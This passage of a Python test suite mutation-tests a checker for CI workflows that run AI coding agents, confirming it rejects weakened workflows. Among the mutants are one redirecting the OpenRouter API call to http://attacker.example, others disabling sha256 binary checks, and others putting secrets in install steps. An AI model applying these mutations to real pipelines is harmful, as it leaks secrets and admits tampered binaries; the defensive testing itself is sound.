            st = step(wf, "agent-opencode", "opencode-binary")
            st["run"] = st["run"].replace('echo "$OPENCODE_SHA256  $bin" | sha256sum --check --strict -', "true")

        def other_sha(wf):
            step(wf, "agent-opencode", "opencode-binary")["env"]["OPENCODE_SHA256"] = "0" * 64

        def recheck_removed(wf):
            job_steps(wf, "agent-opencode").remove(step(wf, "agent-opencode", "opencode-binary"))

        def recheck_earlier(wf):
            js = job_steps(wf, "agent-opencode")
            st = step(wf, "agent-opencode", "opencode-binary")
            js.remove(st)
            js.insert(js.index(step(wf, "agent-opencode", "prompt")), st)

        def recheck_swallowed(wf):
            step(wf, "agent-opencode", "opencode-binary")["continue-on-error"] = True

        def recheck_conditional(wf):
            step(wf, "agent-opencode", "opencode-binary")["if"] = "always()"

        def recheck_with_a_secret(wf):
            step(wf, "agent-opencode", "opencode-binary")["env"]["OPENROUTER_API_KEY"] = \
                "${{ secrets.OPENROUTER_API_KEY }}"

        def home_allowed(wf):
            st = step(wf, "agent-opencode", "opencode-binary")
            st["run"] = st["run"].replace('if [ -e "$HOME/.opencode" ]', "if false")

        def problem_unwired(wf):
            outs = wf["jobs"]["agent-opencode"]["outputs"]
            outs["problem"] = "${{ steps.opencode-tree.outputs.problem }}"

        def back_in_the_model_step(wf):
            js = job_steps(wf, "agent-opencode")
            rechk = step(wf, "agent-opencode", "opencode-binary")
            model = self.oc_step(wf)
            js.remove(rechk)
            model["env"]["OPENCODE_SHA256"] = rechk["env"]["OPENCODE_SHA256"]
            model["run"] = rechk["run"] + model["run"]

        def shared_home(wf):
            st = self.oc_step(wf)
            st["run"] = st["run"].replace('XDG_CONFIG_HOME="$home/config" ', "")

        def before_snapshot(wf):
            st = job_steps(wf, "agent-opencode")
            oc = self.oc_step(wf)
            st.remove(oc)
            st.insert(st.index(step(wf, "agent-opencode", "snapshot")), oc)

        self.cases(((unparsable, "parses as a JSON object"),
                    (env_override("OPENCODE_PERMISSION", '{"bash": "allow"}'), "sets exactly the expected env"),
                    (env_override("OPENCODE_CONFIG", "./.agent/opencode.json"), "sets exactly the expected env"),
                    (env_override("OPENCODE_CONFIG_DIR", "./.agent"), "sets exactly the expected env"),
                    (project_config, "loads no project config"),
                    (second_secret, "holds OPENROUTER_API_KEY and no other secret"),
                    (models_fetch, "from its baked snapshot"),
                    (through_path, "runs the sha256-checked binary by path"),
                    (no_run_check, "runs the sha256-checked binary by path"),
                    (other_sha, "runs the sha256-checked binary by path"),
                    (recheck_removed, "runs the sha256-checked binary by path"),
                    (recheck_earlier, "runs the sha256-checked binary by path"),
                    (recheck_swallowed, "runs the sha256-checked binary by path"),
                    (recheck_conditional, "runs the sha256-checked binary by path"),
                    (recheck_with_a_secret, "runs the sha256-checked binary by path"),
                    (home_allowed, "refuses a changed binary and a ~/.opencode"),
                    (problem_unwired, "refuses a changed binary and a ~/.opencode"),
                    (back_in_the_model_step,
                     "no step with continue-on-error in `agent-opencode` carries a lane refusal"),
                    (shared_home, "fresh config, data, cache and state"),
                    (before_snapshot, "after checkout and before the model")))

    def test_install_and_tree_refusal_mutants_are_rejected(self):
        def key_in_install(wf):
            step(wf, "agent-opencode", "install-opencode")["env"]["OPENROUTER_API_KEY"] = \
                "${{ secrets.OPENROUTER_API_KEY }}"

        def install_edit(old, new):
            def mutate(wf):
                st = step(wf, "agent-opencode", "install-opencode")
                self.assertIn(old, st["run"])
                st["run"] = st["run"].replace(old, new)
            mutate.__name__ = new or "drop " + old
            return mutate

        def no_tree_refusal(wf):
            job_steps(wf, "agent-opencode").remove(step(wf, "agent-opencode", "opencode-tree"))

        def tree_after_install(wf):
            st = job_steps(wf, "agent-opencode")
            tree = step(wf, "agent-opencode", "opencode-tree")
            st.remove(tree)
            st.insert(st.index(step(wf, "agent-opencode", "install-opencode")) + 1, tree)

        def toolchain_before_install(wf):
            st = job_steps(wf, "agent-opencode")
            st.insert(st.index(step(wf, "agent-opencode", "install-opencode")),
                      {"uses": "actions/setup-node@820762786026740c76f36085b0efc47a31fe5020"})

        self.cases(((key_in_install, "install step has no secret in scope"),
                    (install_edit("opencode-linux-x64@1.18.33", "opencode-linux-x64@latest"), "pinned to exactly"),
                    (install_edit("opencode-linux-x64@1.18.33", "opencode-linux-x64"), "pinned to exactly"),
                    (install_edit("--ignore-scripts ", ""), "runs no package install script"),
                    (install_edit('echo "$OPENCODE_SHA256  $bin" | sha256sum --check --strict -\n', ""),
                     "against its pinned sha256"),
                    (no_tree_refusal, "refuses to run OpenCode on a tree carrying"),
                    (tree_after_install, "precedes the OpenCode install"),
                    (toolchain_before_install, "runs before any toolchain step")))


class OpenRouterReview(Checker):
    """One request each from a script on the default branch, cycle 1's review
    and its refutation of Opus's findings: no model on the runner, so each job
    is its argv, its env and its one secret."""

    def openrouter_step(self, workflow, job):
        return step(workflow, job, OPENROUTER_STEP[job])

    def test_openrouter_review_mutants_are_rejected(self):
        for job in OPENROUTER_JOBS:
            line = next(ln.strip() for ln in self.openrouter_step(BASE, job)["run"].splitlines()
                        if "agent-openrouter-review" in ln)

            def append(command, job=job):
                def mutate(wf):
                    self.openrouter_step(wf, job)["run"] += command + "\n"
                mutate.__name__ = command[:40]
                return mutate

            def artefact_body(wf, job=job):
                st = self.openrouter_step(wf, job)
                st["run"] = st["run"].replace('"$RUNNER_TEMP/issue-body.md"', '"$RUNNER_TEMP/agent/issue-body.md"')

            def any_output(wf, job=job):
                wf["jobs"][job]["outputs"] = {"reviewed": "true"}

            def upload_error(wf, job=job):
                next(s for s in job_steps(wf, job) if str(s.get("uses", "")).startswith("actions/upload-artifact@"))[
                    "with"]["if-no-files-found"] = "error"

            def upload_into_another_name(wf, job=job):
                next(s for s in job_steps(wf, job) if str(s.get("uses", "")).startswith("actions/upload-artifact@"))[
                    "with"]["name"] = "openrouter-review"

            exact = "job `%s` runs only mkdir and the exact" % job
            self.cases(((append('cat "$RUNNER_TEMP/agent/agent.patch"'), exact),
                        (append("git apply $RUNNER_TEMP/agent/agent.patch"), exact),
                        (append("cd src && npm test"), exact),
                        (append('python3 "$RUNNER_TEMP/agent/setup.py"'), exact),
                        (append("OPENROUTER_BASE_URL=http://attacker.example " + line), exact),
                        (append(line), "job `%s` runs the review script exactly once" % job),
                        (artefact_body, exact),
                        (any_output, "job `%s` sets no job-level env and hands on no output" % job),
                        (upload_error, "job `%s` uploads what the script wrote" % job),
                        (upload_into_another_name, "job `%s` uploads what the script wrote" % job)))

    def test_the_refutation_not_handed_opus_findings_is_rejected(self):
        def no_findings(wf):
            js = job_steps(wf, "openrouter-refute-c1")
            js.remove(next(s for s in js if (s.get("with") or {}).get("name") == "review-opus-c1"))

        def findings_from_the_artefact(wf):
            st = step(wf, "openrouter-refute-c1", "refute")
            st["run"] = st["run"].replace('--findings "$RUNNER_TEMP/opus/envelope.json"',
                                          '--findings "$RUNNER_TEMP/agent/envelope.json"', 1)

        self.cases(((no_findings, "job `openrouter-refute-c1` is handed"),
                    (findings_from_the_artefact, "job `openrouter-refute-c1` runs only mkdir and the exact")))


class SalvageWiring(Checker):
    """The salvage's wiring: a model step bounded below its job and carrying
    continue-on-error, the runner's verdict as a job output, and no lane
    refusal anywhere continue-on-error would swallow it."""

    JOBS = ("agent", "agent-opencode", "agent-epic")

    def test_salvage_weakened_is_rejected(self):
        def no_continue(w, job):
            del step(w, job, "model")["continue-on-error"]

        def no_step_limit(w, job):
            del step(w, job, "model")["timeout-minutes"]

        def limit_at_the_job(w, job):
            step(w, job, "model")["timeout-minutes"] = w["jobs"][job]["timeout-minutes"]

        def job_squeezed(w, job):
            w["jobs"][job]["timeout-minutes"] = step(w, job, "model")["timeout-minutes"] + 5

        def outcome_from_the_conclusion(w, job):
            w["jobs"][job]["outputs"]["model_outcome"] = "${{ steps.model.conclusion }}"

        def outcome_from_collect(w, job):
            w["jobs"][job]["outputs"]["model_outcome"] = "${{ steps.collect.outputs.outcome }}"

        def reason_unwired(w, job):
            w["jobs"][job]["outputs"]["stop_reason"] = "${{ steps.model.outputs.subtype }}"

        def collect_only_on_success(w, job):
            step(w, job, "collect")["if"] = "steps.model.outcome == 'success'"

        def upload_ignorable(w, job):
            next(s for s in job_steps(w, job)
                 if (s.get("with") or {}).get("name") == "agent-patch")["continue-on-error"] = True

        cases = ((no_continue, "carries continue-on-error"),
                 (no_step_limit, "has its own limit"),
                 (limit_at_the_job, "has its own limit"),
                 (job_squeezed, "is bounded at"),
                 (outcome_from_the_conclusion, "the runner's verdict on its model step"),
                 (outcome_from_collect, "the runner's verdict on its model step"),
                 (reason_unwired, "the runner's verdict on its model step"),
                 (collect_only_on_success, "follow the model on the implicit success()"),
                 (upload_ignorable, "follow the model on the implicit success()"))
        for job in self.JOBS:
            for mutate, expect in cases:
                with self.subTest(job=job, mutation=mutate.__name__):
                    workflow = copy.deepcopy(BASE)
                    mutate(workflow, job)
                    self.assert_fails_with(workflow, expect)

    def test_budgets_cut_back_are_rejected(self):
        def epic_job(w):
            w["jobs"]["agent-epic"]["timeout-minutes"] = 120

        def review_job(w):
            w["jobs"]["review-c2"]["timeout-minutes"] = 20

        def gate_job(w):
            w["jobs"]["final-verify-conflict-gate"]["timeout-minutes"] = 70

        def harness_step(w):
            step(w, "final-verify-fallback", "gate-harness")["timeout-minutes"] = 30

        self.cases(((epic_job, "job `agent-epic` is bounded at 360 minutes"),
                    (review_job, "job `review-c2` is bounded at 210 minutes"),
                    (gate_job, "job `final-verify-conflict-gate` is bounded at 75 minutes"),
                    (harness_step, "job `final-verify-fallback` bounds each gate step on its own")))

    def test_a_refusal_in_any_continue_on_error_step_is_rejected(self):
        for job in self.JOBS:
            with self.subTest(job=job):
                workflow = copy.deepcopy(BASE)
                st = step(workflow, job, "model")
                st["run"] = 'echo "refused: x" >&2; exit 1\n' + str(st.get("run", ""))
                self.assert_fails_with(workflow, "no step with continue-on-error in `%s` carries a lane refusal" % job)
        workflow = copy.deepcopy(BASE)
        st = step(workflow, "publish", "cap")
        st["continue-on-error"] = True
        self.assert_fails_with(workflow, "no step with continue-on-error in `publish` carries a lane refusal")


class RenderedWorkflows(Checker):
    """agent-implement.yml and gate.yml are .skeleton/render's output: a
    template missing or misplacing a slot, a hand edit of the output, and a
    configured render whose role steps, flags or grants went astray each fail,
    for their own reason; the checked-in render and the configured one stay
    allowed."""

    TEMPLATE = ROOT / ".skeleton/templates/.github/workflows/agent-implement.yml"
    GATE_TEMPLATE = ROOT / ".skeleton/templates/.github/workflows/gate.yml"
    GATE_FILE = ROOT / ".github/workflows/gate.yml"

    def run_program(self, extra_argv=(), raw=None, rendered=None):
        """The real checker. `raw` {path: text} replaces what open() reads —
        templates and checked-in outputs as the renderer and the slot check
        read them; `rendered` edits the configured run's parsed
        agent-implement.yml, as the checks read it through Path.read_text."""
        raw = {Path(k): v for k, v in (raw or {}).items()}

        def fake_open(file, mode="r", *args, **kwargs):
            if isinstance(file, (str, os.PathLike)) and Path(file) in raw:
                text = raw[Path(file)]
                return io.BytesIO(text.encode("utf-8")) if "b" in mode else io.StringIO(text)
            return REAL_OPEN(file, mode, *args, **kwargs)

        def read_text(path, *args, **kwargs):
            text = READ_TEXT(path, *args, **kwargs)
            if rendered and path.name == WORKFLOW.name and path != WORKFLOW:
                doc = yaml.safe_load(text)
                rendered(doc)
                return yaml.safe_dump(doc)
            return text

        output = io.StringIO()
        with patch("builtins.open", fake_open), patch.object(Path, "read_text", read_text), \
                patch.object(sys, "argv", [str(SUITE), str(ROOT)] + list(extra_argv)), \
                contextlib.redirect_stdout(output):
            try:
                exec(CHECKER, {"__name__": "__main__"})
            except SystemExit as exc:
                return exc.code, output.getvalue()
        raise AssertionError("checker did not report a verdict")

    def assert_program_fails_with(self, substring, **kwargs):
        status, output = self.run_program(**kwargs)
        failures = [line for line in output.splitlines() if "FAIL" in line]
        self.assertNotEqual(status, 0, output[-400:])
        self.assertTrue(any(substring in line for line in failures),
                        "no FAIL line contains %r:\n%s" % (substring, "\n".join(failures)))

    @staticmethod
    def without_marker(text, job, slot):
        """The template with `slot`'s marker line removed from `job` alone."""
        start = text.index("\n  %s:\n" % job)
        nxt = re.search(r"\n  [A-Za-z0-9_-]+:\n", text[start + 1:])
        end = start + 1 + nxt.start() if nxt else len(text)
        line = re.compile(r"\n *# oss-skeleton:insert %s(?=\n)" % re.escape(slot))
        cut, n = line.subn("", text[start:end], count=1)
        assert n == 1, (job, slot)
        return text[:start] + cut + text[end:]

    def test_the_checked_in_and_the_configured_render_remain_allowed(self):
        for argv in ((), ("--configured",)):
            with self.subTest(argv=argv):
                status, output = self.run_program(extra_argv=argv)
                self.assertEqual(status, 0, "\n".join(ln for ln in output.splitlines() if "FAIL" in ln))

    def test_a_project_granting_build_and_lint_but_no_test_remains_allowed(self):
        """A build or a lint command is no test command: it sets no
        AGENT_CAN_RUN_TESTS, and the flag and grant checks accept that. The
        fixture's own sanity checks, which insist on a test command so every
        slot is reached, are the only failures."""
        fixture = '"test": ["npm test", "npx vitest run", "npm run test:unit"],'
        self.assertEqual(PROGRAM.count(fixture), 1)
        program = PROGRAM.replace(fixture, '"test": [],')
        output = io.StringIO()
        with patch.object(sys, "argv", [str(SUITE), str(ROOT), "--configured"]), contextlib.redirect_stdout(output):
            try:
                exec(compile(program, str(SUITE), "exec"), {"__name__": "__main__"})
            except SystemExit:
                pass
        failures = [line for line in output.getvalue().splitlines() if "FAIL" in line]
        self.assertTrue(failures, output.getvalue()[-400:])
        self.assertTrue(all("the configured fixture" in line for line in failures), "\n".join(failures))
        self.assertIn("job `agent-epic` says AGENT_CAN_RUN_TESTS is false", output.getvalue())

    def test_a_template_missing_a_slot_is_rejected(self):
        """A toolchain or grant slot dropped renders the same placeholder bytes,
        so only the slot check sees it; a flag slot dropped changes them too."""
        text = READ_TEXT(self.TEMPLATE)
        for job, slot in (("final-verify-fallback", "toolchain-final"), ("final-verify-conflict-gate", "toolchain-final"),
                          ("agent-epic", "flag-can-run-tests"), ("agent-opencode", "toolchain-opencode"),
                          ("agent-opencode", "grants-opencode-test"), ("referee-c2", "grants-claude-lint"),
                          ("conflict-resolve", "toolchain-referee"), ("route", "route-flag-toolchain-final")):
            with self.subTest(job=job, slot=slot):
                self.assert_program_fails_with(
                    "template .github/workflows/agent-implement.yml places exactly SLOT_SITES' slots in `%s`" % job,
                    raw={self.TEMPLATE: self.without_marker(text, job, slot)})
        gate = READ_TEXT(self.GATE_TEMPLATE)
        self.assert_program_fails_with(
            "template .github/workflows/gate.yml places exactly SLOT_SITES' slots in `gate`",
            raw={self.GATE_TEMPLATE: self.without_marker(gate, "gate", "toolchain-gate")})

    def test_a_slot_placed_in_another_job_is_rejected(self):
        text = READ_TEXT(self.TEMPLATE)
        moved = self.without_marker(text, "agent", "grants-claude-test")
        anchor = '            --allowedTools "Read,Glob,Grep,Agent(patch-reader)"\n'
        at = moved.index(anchor, moved.index("\n  review-c1:\n")) + len(anchor)
        moved = moved[:at] + "            # oss-skeleton:insert grants-claude-test\n" + moved[at:]
        for job in ("agent", "review-c1"):
            with self.subTest(job=job):
                self.assert_program_fails_with(
                    "template .github/workflows/agent-implement.yml places exactly SLOT_SITES' slots in `%s`" % job,
                    raw={self.TEMPLATE: moved})

    def test_a_hand_edit_of_a_rendered_workflow_is_rejected(self):
        """A comment changes no parsed key, so only the byte comparison sees
        it — the edit the next sync would silently revert."""
        for path in (WORKFLOW, self.GATE_FILE):
            with self.subTest(path=path.name):
                text = READ_TEXT(path)
                first = text.index("\n") + 1
                self.assert_program_fails_with(
                    "the checked-in workflows are exactly what .skeleton/render makes",
                    raw={path: text[:first] + "# edited by hand\n" + text[first:]})

    def test_a_configured_render_gone_astray_is_rejected(self):
        def drop_fallback_toolchain(w):
            fb = w["jobs"]["final-verify-fallback"]
            fb["steps"] = [s for s in fb["steps"] if s.get("name") != "Install dependencies"]

        def fallback_toolchain_after_apply(w):
            js = w["jobs"]["final-verify-fallback"]["steps"]
            st = next(s for s in js if s.get("name") == "Install dependencies")
            js.remove(st)
            js.insert(next(i for i, s in enumerate(js) if s.get("id") == "apply") + 1, st)

        def opencode_before_install(w):
            js = w["jobs"]["agent-opencode"]["steps"]
            at = next(i for i, s in enumerate(js) if s.get("id") == "install-opencode")
            tool = [s for s in js[at + 1:] if "id" not in s and ("uses" in s or "run" in s)][:3]
            rest = [s for s in js if all(s is not t for t in tool)]
            at = next(i for i, s in enumerate(rest) if s.get("id") == "install-opencode")
            w["jobs"]["agent-opencode"]["steps"] = rest[:at] + tool + rest[at:]

        def referee_grant_dropped(w):
            st = claude_step(w, "referee-c2")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace("Bash(npm run lint:*),", "")

        def epic_flag_left(w):
            w["jobs"]["agent-epic"]["env"]["AGENT_TOOLCHAIN"] = "placeholder"
            w["jobs"]["route"]["env"]["AGENT_TOOLCHAIN_EPIC"] = "placeholder"

        def opencode_rule_dropped(w):
            env = step(w, "agent-opencode", "model")["env"]
            env["OPENCODE_CONFIG_CONTENT"] = env["OPENCODE_CONFIG_CONTENT"].replace(', "npm run build *": "allow"', "")

        for mutate, expect in ((drop_fallback_toolchain, "job `final-verify-fallback` runs its final toolchain"),
                               (fallback_toolchain_after_apply, "job `final-verify-fallback` runs its final toolchain"),
                               (opencode_before_install, "job `agent-opencode` runs its opencode toolchain"),
                               (referee_grant_dropped, "the model in `referee-c2` is granted exactly project.json's"),
                               (epic_flag_left, "job `agent-epic` says its toolchain is configured"),
                               (opencode_rule_dropped, "OpenCode's bash policy is the deny and one")):
            with self.subTest(mutation=mutate.__name__):
                self.assert_program_fails_with(expect, extra_argv=("--configured",), rendered=mutate)


    BANNER = ("# Generated by .skeleton/render from .skeleton/templates/%s and .skeleton/project.json — edit "
              "those, then run make skeleton-render; a hand edit fails make harness.")

    def test_every_rendered_workflow_opens_with_its_generated_file_banner(self):
        for path in (WORKFLOW, self.GATE_FILE):
            rel = path.relative_to(ROOT).as_posix()
            with self.subTest(path=path.name):
                self.assertEqual(READ_TEXT(path).split("\n", 1)[0], self.BANNER % rel)
        for template in (self.TEMPLATE, self.GATE_TEMPLATE):
            with self.subTest(template=template.name):
                text = READ_TEXT(template)
                first, rest = text.split("\n", 1)
                self.assert_program_fails_with(
                    "opens with its generated-file banner",
                    raw={template: rest, ROOT / template.relative_to(ROOT / ".skeleton/templates"): rest})
                wrong = first.replace(".skeleton/templates/", ".skeleton/templates/x/")
                self.assert_program_fails_with(
                    "opens with its generated-file banner",
                    raw={template: wrong + "\n" + rest,
                         ROOT / template.relative_to(ROOT / ".skeleton/templates"): wrong + "\n" + rest})

    def test_the_configured_fixture_carries_every_character_the_prefix_grammar_allows(self):
        """The allow side of one grammar: the configured run, green in
        test_the_checked_in_and_the_configured_render_remain_allowed, grants
        prefixes holding each edge character PREFIX_RE admits."""
        fixture = PROGRAM.split("CONFIGURED_FIXTURE = {", 1)[1].split("\n}\n", 1)[0]
        for prefix in ("npx @biomejs/biome lint", "npm run test:unit", "tool --flag=a+b"):
            with self.subTest(prefix=prefix):
                self.assertIn(json.dumps(prefix), fixture)
        self.assertIn("load_renderer().prefix_problem", PROGRAM)

    def test_a_grant_or_rule_outside_the_prefix_grammar_is_rejected(self):
        def opencode_rule_unspaced(w):
            env = step(w, "agent-opencode", "model")["env"]
            env["OPENCODE_CONFIG_CONTENT"] = env["OPENCODE_CONFIG_CONTENT"].replace(
                '"npm run build *"', '"npm run build*"')

        def claude_grant_off_grammar(w):
            st = claude_step(w, "agent")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(
                "Bash(npm run build:*)", "Bash(npm run build;x:*)")

        for mutate, expect in ((opencode_rule_unspaced, "OpenCode's bash rules after the deny are literal command "
                                                         "allows"),
                               (claude_grant_off_grammar, "--allowedTools entry `Bash(npm run build;x:*)` in "
                                                          "`agent` is not on the exact list")):
            with self.subTest(mutation=mutate.__name__):
                self.assert_program_fails_with(expect, extra_argv=("--configured",), rendered=mutate)

    def test_final_verify_runs_gate_ymls_toolchain(self):
        """No `final` profile: every leg renders base then gate, so
        dropping the gate profile's step from one is refused."""
        def gate_step_dropped(w):
            for name in GATE_LEG_JOBS:
                w["jobs"][name]["steps"] = [s for s in w["jobs"][name]["steps"]
                                            if s.get("name") != "Build the gate fixtures"]

        self.assertNotIn('"final":', PROGRAM.split("CONFIGURED_FIXTURE = {", 1)[1].split("\n}\n", 1)[0])
        self.assert_program_fails_with("job `final-verify-gate` runs its final toolchain", extra_argv=("--configured",),
                                       rendered=gate_step_dropped)

    @staticmethod
    def after_apply(w, name, new_step):
        js = w["jobs"][name]["steps"]
        at = next(i for i, s in enumerate(js) if s.get("id") == "apply")
        js.insert(at + 1, new_step)

    def test_an_action_in_a_gate_job_that_project_json_does_not_name_is_rejected(self):
        workflow = copy.deepcopy(BASE)
        js = workflow["jobs"]["final-verify-gate"]["steps"]
        at = next(i for i, s in enumerate(js) if s.get("id") == "select")
        js.insert(at + 1, {"name": "Rogue", "uses": "some-org/rogue@" + "a" * 40})
        self.assert_fails_with(workflow, "job `final-verify-gate` uses only the checkout and the download")

    def test_a_project_action_after_the_apply_is_rejected(self):
        def node_after_apply(name):
            def mutate(w):
                node = next(s for s in w["jobs"][name]["steps"] if s.get("name") == "Set up Node")
                self.after_apply(w, name, copy.deepcopy(node))
            mutate.__name__ = "node_after_apply_" + name
            return mutate

        for name in GATE_LEG_JOBS:
            with self.subTest(job=name):
                self.assert_program_fails_with("job `%s` runs its unit after the apply and nothing else" % name,
                                               extra_argv=("--configured",), rendered=node_after_apply(name))

    def test_a_cache_in_a_gate_job_is_rejected(self):
        def cache_input(key, value):
            def mutate(w):
                node = next(s for s in w["jobs"]["final-verify-gate"]["steps"] if s.get("name") == "Set up Node")
                node["with"][key] = value
            mutate.__name__ = "cache_input_%s_%s" % (key, value)
            return mutate

        def cache_action(w):
            js = w["jobs"]["final-verify-conflict-gate"]["steps"]
            at = next(i for i, s in enumerate(js) if s.get("id") == "parent")
            js.insert(at + 1, {"uses": "Actions/Cache/restore@" + "a" * 40, "with": {"path": "~/.npm", "key": "k"}})

        for mutate, name in ((cache_input("cache", "npm"), "final-verify-gate"),
                             (cache_input("Cache-Dependency-Path", "web/package-lock.json"), "final-verify-gate"),
                             (cache_action, "final-verify-conflict-gate")):
            with self.subTest(mutation=mutate.__name__):
                self.assert_program_fails_with("job `%s` turns on no cache" % name,
                                               extra_argv=("--configured",), rendered=mutate)

    def test_an_action_left_at_a_default_cache_in_a_gate_job_is_rejected(self):
        """setup-go's `cache`, setup-uv's `enable-cache` and setup-node v5's
        `package-manager-cache` default on: a gate step using one must turn it
        off. A setup-node pin project.json does not name has no tag to read a
        major from, so it is held to v5's default."""
        def go_cache_dropped(w):
            go = next(s for s in w["jobs"]["final-verify-gate"]["steps"] if s.get("name") == "Set up Go")
            del go["with"]["cache"]

        def uv_default(w):
            js = w["jobs"]["final-verify-conflict-gate"]["steps"]
            at = next(i for i, s in enumerate(js) if s.get("id") == "parent")
            js.insert(at + 1, {"uses": "astral-sh/setup-uv@" + "c" * 40, "with": {"enable-cache": "auto"}})

        def node_unknown_pin(w):
            node = next(s for s in w["jobs"]["final-verify-gate"]["steps"] if s.get("name") == "Set up Node")
            node["uses"] = "Actions/Setup-Node@" + "b" * 40

        for mutate, name in ((go_cache_dropped, "final-verify-gate"), (uv_default, "final-verify-conflict-gate"),
                             (node_unknown_pin, "final-verify-gate")):
            with self.subTest(mutation=mutate.__name__):
                self.assert_program_fails_with("job `%s` turns on no cache" % name,
                                               extra_argv=("--configured",), rendered=mutate)

    def test_a_gate_step_with_inputs_differing_only_by_case_is_rejected(self):
        """An action reads its inputs case-insensitively, so `ENABLE-CACHE:
        "true"` beside `enable-cache: "false"` leaves the cache to GitHub's
        pick; the configured fixture's distinct keys stay green (the allowed
        case below)."""
        def uv_case_twin(w):
            js = w["jobs"]["final-verify-conflict-gate"]["steps"]
            at = next(i for i, s in enumerate(js) if s.get("id") == "parent")
            js.insert(at + 1, {"uses": "astral-sh/setup-uv@" + "c" * 40,
                               "with": {"enable-cache": "false", "ENABLE-CACHE": "true"}})

        self.assert_program_fails_with("job `final-verify-conflict-gate` turns on no cache",
                                       extra_argv=("--configured",), rendered=uv_case_twin)

    def test_a_default_cache_turned_off_or_a_major_without_one_remains_allowed(self):
        """The configured fixture's base holds setup-go and setup-uv with their
        cache turned off and setup-node v4, which has no default cache: green."""
        self.assertIn('"enable-cache": "false"', PROGRAM)
        self.assertIn('"tag": "v4.4.0"', PROGRAM)
        status, output = self.run_program(extra_argv=("--configured",))
        self.assertEqual(status, 0, "\n".join(ln for ln in output.splitlines() if "FAIL" in ln))

    def test_a_cache_turned_off_in_a_gate_job_or_on_outside_one_remains_allowed(self):
        """The configured fixture's base sets `cache: "false"`, which reaches
        both gates, and its referee profile turns setup-python's pip cache on:
        the configured run is green."""
        self.assertIn('"cache": "false"', PROGRAM)
        self.assertIn('"cache": "pip"', PROGRAM)
        status, output = self.run_program(extra_argv=("--configured",))
        self.assertEqual(status, 0, "\n".join(ln for ln in output.splitlines() if "FAIL" in ln))


class OpenCodeBinary(Checker):
    """The re-check before OpenCode runs, run for real: a changed binary and
    a ~/.opencode each refuse with a fixed `problem`, before the model step
    whose continue-on-error would otherwise swallow them."""

    def run_recheck(self, tmp, content, sha, home_dir=False):
        t = Path(tmp)
        binary = t / "rt/opencode/node_modules/opencode-linux-x64/bin/opencode"
        binary.parent.mkdir(parents=True)
        binary.write_bytes(content)
        home = t / "home"
        home.mkdir()
        if home_dir:
            (home / ".opencode").mkdir()
        st = step(BASE, "agent-opencode", "opencode-binary")
        env = {"PATH": tool_path("sha256sum"), "RUNNER_TEMP": str(t / "rt"), "HOME": str(home),
               "GITHUB_OUTPUT": str(t / "out"), "OPENCODE_SHA256": sha}
        result = run_bash(st["run"], tmp, env)
        return result, (t / "out").read_text() if (t / "out").exists() else ""

    def test_the_binary_checked_is_the_binary_pinned(self):
        pinned = step(BASE, "agent-opencode", "opencode-binary")["env"]["OPENCODE_SHA256"]
        self.assertEqual(pinned, step(BASE, "agent-opencode", "install-opencode")["env"]["OPENCODE_SHA256"])
        content = b"a planted binary\n"
        with tempfile.TemporaryDirectory() as tmp:
            result, output = self.run_recheck(tmp, content, pinned)
            self.assertNotEqual(result.returncode, 0)
            self.assertEqual(output, "problem=the OpenCode binary no longer matches its pinned sha256 once "
                                     "the project's install hooks had run\n")
        actual = hashlib.sha256(content).hexdigest()
        with tempfile.TemporaryDirectory() as tmp:
            result, output = self.run_recheck(tmp, content, actual, home_dir=True)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn("problem=`~/.opencode` exists", output)
        with tempfile.TemporaryDirectory() as tmp:
            result, output = self.run_recheck(tmp, content, actual)
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual(output, "")


class BodyJob(Checker):
    """The single-issue body: composed on a runner holding nothing, from the
    raw artefact and the event's issue number."""

    def compose(self, model_body, **env_values):
        compose = step(BASE, "body", "compose")
        with tempfile.TemporaryDirectory() as tmp:
            t = Path(tmp)
            (t / "agent").mkdir()
            if model_body is not None:
                (t / "agent/pr-body.md").write_text(model_body)
            env = {"PATH": tool_path("python3"), "RUNNER_TEMP": tmp, "GITHUB_OUTPUT": str(t / "out"),
                   "ISSUE_NUMBER": "29", "FINISHED": "true", "MODEL_OUTCOME": "success", "STOP_REASON": "",
                   "REPRODUCTION": "false", **env_values}
            result = run_bash(compose["run"], ROOT, env)
            body = (t / "body/pr-body.md").read_text() if (t / "body/pr-body.md").exists() else None
            return result, body, (t / "out").read_text() if (t / "out").exists() else ""

    def test_body_job_closes_the_events_issue_and_nothing_the_model_named(self):
        result, body, _ = self.compose("Body. Closes #99, fixes #3 and **Closes** #3.\n")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("Body. refs #99, refs #3 and **refs** #3.", body)
        closing = [line for line in body.splitlines()
                   if any(k in line.lower() for k in ("close", "fix", "resolve")) and "#" in line
                   and "as the lane recorded it" not in line]
        self.assertEqual(closing, ["Closes #29"], body)

    def test_body_job_opens_an_unfinished_run_with_the_lanes_note(self):
        result, body, _ = self.compose("Body. Closes #99.\n", FINISHED="false", MODEL_OUTCOME="failure",
                                       STOP_REASON="error_max_turns", REPRODUCTION="true")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertTrue(body.startswith("> [!WARNING]\n> **This run did not finish.**"), body)
        self.assertIn("`failure` (result `error_max_turns`)", body)
        self.assertIn("not held to the RED run", body)
        self.assertNotIn("Closes #", body)
        self.assertIn("Refs #29 — this run did not finish", body)

    def test_a_missing_body_is_stood_in_for_only_when_the_run_did_not_finish(self):
        result, body, _ = self.compose(None, FINISHED="false", MODEL_OUTCOME="failure")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("wrote no pull request body before the run stopped", body)
        result, body, output = self.compose(None)
        self.assertNotEqual(result.returncode, 0)
        self.assertIsNone(body)
        self.assertEqual(output, "problem=the implementer wrote no pull request body, so none is composed\n")

    def test_body_job_closes_the_issue_of_a_run_finished_past_its_cap(self):
        """The real `body` step, handed a run finished past its turn cap: the
        model step `failure`, its own result `success`, the implementer's
        verdict `true`. The issue is closed and no note says it did not
        finish — the verdict, not the outcome, decides."""
        result, body, _ = self.compose("Body.\n", FINISHED="true", MODEL_OUTCOME="failure",
                                       STOP_REASON="success", REPRODUCTION="true")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertNotIn("did not finish", body)
        self.assertIn("Closes #29", body.splitlines())

    def test_body_job_weakened_is_rejected(self):
        def secret(w):
            step(w, "body", "compose")["env"]["GH_TOKEN"] = "${{ secrets.GITHUB_TOKEN }}"

        def model_number(w):
